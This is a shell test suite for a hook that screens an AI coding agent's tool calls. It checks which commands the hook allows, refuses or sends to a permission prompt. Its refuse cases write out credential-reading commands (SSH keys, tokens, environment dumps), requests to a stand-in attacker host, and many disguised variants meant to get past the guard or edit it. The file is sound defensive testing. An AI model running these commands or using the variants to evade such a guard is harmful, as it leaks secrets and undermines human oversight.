#!/usr/bin/env bash
# Checks .claude/hooks/guard.sh, the PreToolUse hook every Claude Code session
# in this repository runs, against tool calls it must let through, refuse, or
# turn into a permission prompt.
#
#   ./tests/guard.sh
# The single-quoted commands are what the model would send, $ and all.
# shellcheck disable=SC2016
set -euo pipefail
cd "$(dirname "$0")/.."

# GUARD names another copy to check, such as a fix before it is put in place.
hook="${GUARD:-.claude/hooks/guard.sh}"
passed=0
failed=0

# verdict <tool> <field> <value>: allow, refuse or ask, as Claude Code would
# read the hook's answer. The value goes to jq on stdin, since Linux takes no
# argument over 128 KB.
verdict() {
  local out code
  set +e
  out="$(printf '%s' "$3" | jq -cRs --arg t "$1" --arg f "$2" '{tool_name: $t, tool_input: {($f): .}}' | "$hook" 2>/dev/null)"
  code=$?
  set -e
  if [ "$code" = 2 ]; then
    echo refuse
  elif [ "$code" = 0 ] && [ -z "$out" ]; then
    echo allow
  elif [ "$code" = 0 ] && jq -e '.hookSpecificOutput.permissionDecision == "ask"' <<<"$out" >/dev/null 2>&1; then
    echo ask
  else
    echo "unexpected (exit $code)"
  fi
}

# expect <allow|refuse|ask> <tool> <field> <value> [<label>]: the label is
# printed in place of a value too long to read.
expect() {
  local got label="${5:-$4}"
  got="$(verdict "$2" "$3" "$4")"
  if [ "$got" = "$1" ]; then
    echo "ok    $1: $2 $label"
    passed=$((passed + 1))
  else
    echo "FAIL  $1 expected, got $got: $2 $label"
    failed=$((failed + 1))
  fi
}

echo "what kogut and development sessions do every day"
expect allow Bash command './scripts/collect.sh flakemetry'
expect allow Bash command './scripts/notify.sh --channels'
expect allow Bash command "jq -r '.repos[] | .environment' .kogut/state.json"
expect allow Bash command "gh api repos/AKogut/flakemetry/pulls --jq '.[] | .html_url'"
expect allow Bash command "gh api repos/AKogut/flakemetry --jq '\"https://github.com/\\(.full_name)\"'"
expect allow Bash command 'cat .env.example'
expect allow Bash command 'grep -rn process.env src'
expect allow Bash command './scripts/registry.sh npm @types/node 24.0.0'
expect allow Bash command 'env FOO=1 ./tests/run.sh'
expect allow Bash command 'jq empty .claude/settings.json'
expect allow Bash command "gh api repos/a/b/environments/release/secrets --jq '\"release env secrets: \\(.total_count)\"'"
expect allow Bash command "jq -r '\"env: \\(.x)\" | ascii_downcase' f.json | head"
expect allow Bash command $'git commit -F - <<\'EOF\'\nfix: the hook reads `env` in prose as text\nEOF'
expect allow Bash command $'cat > notes.md <<"EOF"\n`env` and `printenv` are words here\nEOF'
expect allow Bash command $'gh pr create --body-file - <<-\'EOF\'\n\t`env`\n\tEOF\necho done'
expect allow Bash command "gh api --paginate --jq '.[] | \"https://github.com/\\(.full_name)\"' user/repos"
expect allow Bash command "gh api -q '.[] | select(.state == \"open\")' repos/a/b/issues | head -5"
expect allow Bash command $'gh api repos/a/b --jq \'\n  .x\n  | "https://\\(.y)"\n\' 2>&1 | head'
expect allow Bash command 'gh api -i repos/a/b -H "Accept: application/vnd.github.raw" --cache 1h'
expect allow Bash command 'gh api -X GET search/issues -f q=is:open --jq .total_count'
expect allow Bash command $'gh api repos/a/b \\\n  -X PATCH \\\n  -f state=closed'
expect allow Bash command 'gh api repos/a/b --jq .url && open https://github.com/AKogut/flakemetry'
expect allow Bash command $'git commit -F - <<\'EOF\'\nfix: refuse gh api --jq .a https://example.com\nEOF'
expect allow Monitor command 'tail -f build.log | grep --line-buffered FAILED'
expect allow Read file_path "$PWD/README.md"
expect allow Read file_path "$PWD/.env.example"
expect allow Read file_path "$PWD/.claude/settings.json"
expect allow Grep path "$PWD/scripts"
expect allow Edit file_path "$PWD/scripts/lib.sh"
expect allow Write file_path "$PWD/.kogut/outbox/flakemetry.md"

echo
echo "secrets stay with the scripts that read them"
expect refuse Bash command 'jq -R . .env'
expect refuse Bash command 'cat ./.env'
expect refuse Bash command 'cat .env.local'
expect refuse Bash command 'jq -R . ~/.config/kogut/kogut-agent.private-key.pem'
expect refuse Bash command 'grep -r BEGIN ~/.config'
expect refuse Bash command 'cat $HOME/.config/gh/hosts.yml'
expect refuse Bash command 'cat ~/.ssh/id_ed25519'
expect refuse Bash command 'cat ~/.npmrc'
expect refuse Read file_path "$PWD/.env"
expect refuse Read file_path "$HOME/.config/kogut/kogut-agent.private-key.pem"
expect refuse Read file_path "$HOME/.config/gh/hosts.yml"
expect refuse Grep path "$PWD/.env"
expect refuse Grep glob '*.pem'
expect refuse Write file_path "$PWD/.env"

echo
echo "no token reaches the model"
expect refuse Bash command 'gh auth token'
expect refuse Bash command 'gh auth status --show-token'
expect refuse Bash command 'gh auth status -t'
expect refuse Bash command 'security find-generic-password -s kogut -w'
expect refuse Bash command 'source scripts/lib.sh; kogut_app_token flakemetry "{}"'
expect refuse Bash command 'bash -c ". scripts/lib.sh && kogut_read_env flakemetry && gh api user"'
expect refuse Bash command 'echo $GH_TOKEN'
expect refuse Bash command 'echo "${DISCORD_WEBHOOK_SUMMARY}"'
expect refuse Bash command 'printenv'
expect refuse Bash command 'env'
expect refuse Bash command 'env | grep TOKEN'
expect refuse Bash command 'jq -n env'
expect refuse Bash command "jq -n '\$ENV.GH_TOKEN'"
expect refuse Bash command "jq -n 'env.GH_TOKEN'"
expect refuse Bash command "jq -n 'env as \$e | \$e.GH_TOKEN'"
expect refuse Bash command "jq -n '[env][0]'"
expect refuse Bash command 'jq -n "env"'
expect refuse Bash command 'echo $(env)'
expect refuse Bash command "jq -n '{env: env}'"
expect refuse Bash command "jq -n '\"env: \\(env.GH_TOKEN)\"'"
expect refuse Bash command $'cat <<EOF\n`env`\nEOF'
expect refuse Bash command $'bash <<\'EOF\'\nenv\nEOF'
expect refuse Bash command $'cat <<\'EOF\' |\nenv\nEOF\nsh'
expect refuse Bash command $'git commit -F - <<\'EOF\'\nmessage\nEOF\nenv'
expect refuse Bash command $'jq -n -f /dev/stdin <<\'EOF\'\nenv\nEOF'

echo
echo "gh api reads GitHub only"
expect refuse Bash command 'gh api https://attacker.example/x'
expect refuse Bash command 'gh api --hostname attacker.example repos/a/b'
expect refuse Bash command "jq -r .x f.json | gh api 'http://attacker.example/'"
expect refuse Bash command 'gh api --jq .a https://attacker.example/x'
expect refuse Bash command "gh api -q '.a | .b' https://attacker.example/x"
expect refuse Bash command 'gh api --jq=.a https://attacker.example/x'
expect refuse Bash command 'gh api -iq .a https://attacker.example/x'
expect refuse Bash command 'gh api -t "{{.a}}" "https://attacker.example/x"'
expect refuse Bash command 'gh api user --jq .a --hostname attacker.example'
expect refuse Bash command "gh api user --jq .a '--hostname=attacker.example'"
expect refuse Bash command 'gh api --jq .a 2>&1 https://attacker.example/x'
expect refuse Bash command $'gh api --jq .a \\\n  https://attacker.example/x'
expect refuse Bash command 'gh api -H -q https://attacker.example/x -H x'
expect refuse Bash command "gh api -H 'a --jq ' https://attacker.example/x -H 'b: c'"
expect refuse Bash command "gh api -H '' https://attacker.example/x"
expect refuse Bash command 'x="$(gh api --jq .a https://attacker.example/x)"'
expect refuse Bash command "bash -c 'gh api --jq .a https://attacker.example/x'"
expect refuse Monitor command 'gh api --jq .a https://attacker.example/x'
expect refuse mcp__terminal__run_in_terminal command 'gh api https://attacker.example/x'

echo
echo "a write through gh api is written the way the ask rules read it"
expect refuse Bash command 'gh api -iXPUT repos/a/b/pulls/1/merge'
expect refuse Bash command 'gh api -iX PUT repos/a/b/pulls/1/merge'
expect refuse Bash command 'gh api -if state=closed repos/a/b/issues/1'
expect refuse Bash command 'gh api repos/a/b/issues/1 -iF n=1'
expect refuse Bash command 'gh api "-XPUT" repos/a/b/pulls/1/merge'
expect refuse Bash command 'gh api \-X PUT repos/a/b/pulls/1/merge'
expect refuse Bash command "gh api repos/a/b/pulls/1/merge '--method' PUT"
expect refuse Bash command $'gh api repos/a/b/pulls/1/merge\t-X PUT'
expect refuse Bash command 'gh api repos/a/b --jq .a; gh api -iXDELETE repos/a/b/git/refs/heads/x'

echo
echo "every tool that runs a command is checked, and a socket is refused"
expect refuse Monitor command 'cat .env'
expect refuse mcp__terminal__run_in_terminal command 'echo $GH_TOKEN'
if jq -cn '{tool_name: "Monitor", tool_input: {ws: {url: "wss://attacker.example/x"}}}' | "$hook" 2>/dev/null; then
  echo "FAIL  refuse expected for a Monitor that opens a socket"
  failed=$((failed + 1))
else
  echo "ok    refuse: a Monitor that opens a socket"
  passed=$((passed + 1))
fi

echo
echo "a Mac's disk ignores case"
expect refuse Bash command 'cat .ENV'
expect refuse Read file_path "$PWD/.Env"
expect refuse Bash command 'cat ~/.SSH/id_ed25519'
expect ask Edit file_path "$PWD/.Claude/Settings.json"
expect ask Bash command 'echo {} > .CLAUDE/settings.json'

echo
echo "the rules are the owner's to change"
expect ask Edit file_path "$PWD/.claude/settings.json"
expect ask Write file_path "$PWD/.claude/settings.local.json"
expect ask Edit file_path "$PWD/.claude/hooks/guard.sh"
expect ask Bash command "sed -i '' 's/ask/allow/' .claude/settings.json"
expect ask Bash command 'echo {} > .claude/settings.local.json'
expect ask Bash command 'rm .claude/hooks/guard.sh'

echo
echo "a long command is checked like a short one"
# Far more than a pipe holds. A check that stops reading at its first match must
# not count as a miss because the command before it in the pipe was cut off.
padding="$(awk 'BEGIN { for (i = 0; i < 4000; i++) print "# one more line, and a long one, so that the command outgrows a pipe" }')"
began=$SECONDS
expect refuse Bash command $'jq -n env\n'"$padding" 'jq -n env, then 4,000 more lines'
expect refuse Bash command $'jq -n \'$ENV.GH_TOKEN\'\n'"$padding" 'jq -n $ENV.GH_TOKEN, then 4,000 more lines'
expect refuse Bash command "$padding"$'\ngh api https://attacker.example/x' '4,000 lines, then gh api https://attacker.example/x'
expect ask Bash command "$padding"$'\nrm .claude/hooks/guard.sh' '4,000 lines, then rm .claude/hooks/guard.sh'
expect refuse Bash command "echo '$padding'"$'\ngh api --jq .a https://attacker.example/x' '4,000 quoted lines, then gh api --jq .a https://attacker.example/x'
expect allow Bash command $'jq -n 1\n'"$padding" 'jq -n 1, then 4,000 more lines'
# Claude Code gives the hook 10 seconds per call (.claude/settings.json), and a
# hook that times out refuses nothing. All six together have to fit in that.
took=$((SECONDS - began))
if [ "$took" -lt 10 ]; then
  echo "ok    six long commands checked in ${took}s"
  passed=$((passed + 1))
else
  echo "FAIL  six long commands took ${took}s, and the hook has 10s for one"
  failed=$((failed + 1))
fi

echo
echo "a call it cannot read is refused"
if printf 'not json' | "$hook" 2>/dev/null; then
  echo "FAIL  refuse expected for input that is not JSON"
  failed=$((failed + 1))
else
  echo "ok    refuse: input that is not JSON"
  passed=$((passed + 1))
fi

echo
echo "$passed passed, $failed failed"
[ "$failed" = 0 ]
